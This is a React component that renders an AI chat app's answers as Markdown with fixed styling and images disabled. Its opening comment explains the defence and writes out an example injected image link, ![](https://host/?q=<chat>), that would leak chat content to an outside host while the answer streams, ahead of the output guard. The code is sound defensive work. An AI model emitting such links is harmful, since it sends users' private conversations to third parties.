"use client";
// Markdown for answers. react-markdown does not render raw HTML, so model output cannot inject markup.
// Images are never rendered: an image URL is fetched without a click, so an injected ![](https://host/?q=<chat>) would
// send data out while the tokens stream, before the output guard checks the final answer. The CSP (proxy.ts) blocks them too.
import ReactMarkdown, { type Components } from "react-markdown";

const components: Components = {
  p: ({ children }) => <p className="mb-2 last:mb-0">{children}</p>,
  ul: ({ children }) => <ul className="mb-2 list-disc space-y-1 pl-5">{children}</ul>,
  ol: ({ children }) => <ol className="mb-2 list-decimal space-y-1 pl-5">{children}</ol>,
  strong: ({ children }) => <strong className="font-semibold">{children}</strong>,
  h1: ({ children }) => <h3 className="mb-2 font-semibold">{children}</h3>,
  h2: ({ children }) => <h3 className="mb-2 font-semibold">{children}</h3>,
  h3: ({ children }) => <h3 className="mb-2 font-semibold">{children}</h3>,
  a: ({ href, children }) => (
    <a href={href} target="_blank" rel="noopener noreferrer" className="text-blue-700 underline hover:text-blue-900 dark:text-blue-400">
      {children}
    </a>
  ),
  code: ({ children }) => <code className="rounded bg-zinc-100 px-1 font-mono text-[0.9em] dark:bg-zinc-800">{children}</code>,
};

export function Markdown({ text }: { text: string }) {
  return (
    <ReactMarkdown components={components} disallowedElements={["img"]} unwrapDisallowed>
      {text}
    </ReactMarkdown>
  );
}
